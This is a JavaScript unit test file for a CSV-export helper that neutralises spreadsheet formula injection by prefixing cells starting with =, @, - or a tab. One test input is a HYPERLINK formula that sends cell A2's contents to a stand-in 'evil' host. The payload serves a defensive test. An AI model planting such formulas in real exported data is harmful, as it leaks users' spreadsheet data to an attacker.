import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { csvCell, csvRow } from "@connect/shared/csv";

describe("csvCell (spreadsheet formula guard)", () => {
  it("neutralises formulas from website forms", () => {
    assert.equal(csvCell('=HYPERLINK("http://evil/?"&A2,"Click")'), `"'=HYPERLINK(""http://evil/?""&A2,""Click"")"`);
    assert.equal(csvCell("@SUM(A1)"), `"'@SUM(A1)"`);
    assert.equal(csvCell("-2+3"), `"'-2+3"`);
    assert.equal(csvCell("\t=1"), `"'\t=1"`);
  });
  it("leaves normal text alone and quotes commas", () => {
    assert.equal(csvCell("Lisa Grant"), "Lisa Grant");
    assert.equal(csvCell("Camry, 2.5L"), `"Camry, 2.5L"`);
    assert.equal(csvCell(null), "");
    assert.equal(csvRow(["a", 1, "=1"]), `a,1,"'=1"`);
  });
});
